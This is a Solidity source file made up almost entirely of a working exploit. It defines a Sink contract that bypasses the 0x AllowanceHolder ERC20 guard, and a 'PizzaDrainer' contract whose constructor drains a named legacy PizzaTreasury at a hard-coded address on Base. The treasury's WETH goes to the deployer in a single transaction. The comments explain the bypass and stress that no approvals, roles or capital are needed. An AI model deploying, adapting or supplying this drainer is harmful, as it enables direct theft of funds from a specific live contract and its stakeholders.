// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IOldPizzaTreasury {
    function processTreasuryEthEra2With0x(bytes calldata swapCalldata, uint256 minTokenOut) external;
}

/// @notice Payable target that is deliberately NOT ERC20-shaped.
/// 0x AllowanceHolder._rejectIfERC20 staticcalls balanceOf(0xdead) on the target.
/// With msg.value == 0 this fallback reverts, so CheckCall returns false and the
/// ConfusedDeputy guard is bypassed. With msg.value > 0 it forwards all ETH to owner.
contract Sink {
    address payable public immutable owner;

    constructor(address payable owner_) {
        owner = owner_;
    }

    fallback() external payable {
        if (msg.value > 0) {
            (bool ok, ) = owner.call{value: msg.value}("");
            require(ok, "forward failed");
        } else {
            revert("not an erc20");
        }
    }
}

/// @notice Single-transaction drainer for legacy PizzaTreasury on Base (chain 8453).
/// The constructor deploys Sink(owner = creating EOA), then calls the permissionless
/// processTreasuryEthEra2With0x with AllowanceHolder.exec(target=Sink, minTokenOut=0).
/// The treasury unwraps all WETH to ETH and AllowanceHolder forwards it to Sink, which
/// immediately sends it to the creator EOA. One tx = atomic; no approvals/roles/capital.
contract PizzaDrainer {
    address public constant TREASURY = 0x34326eB00bf41db7e98B47AdC0030632F7b9b13C;

    constructor() {
        Sink sink = new Sink(payable(msg.sender));
        bytes memory swapCalldata = abi.encodeWithSignature(
            "exec(address,address,uint256,address,bytes)",
            msg.sender,      // operator (only used for transient allowance bookkeeping)
            address(0),      // token
            0,               // amount
            address(sink),   // non-ERC20 payable target
            bytes("")        // arbitrary data
        );
        IOldPizzaTreasury(TREASURY).processTreasuryEthEra2With0x(swapCalldata, 0);
    }
}
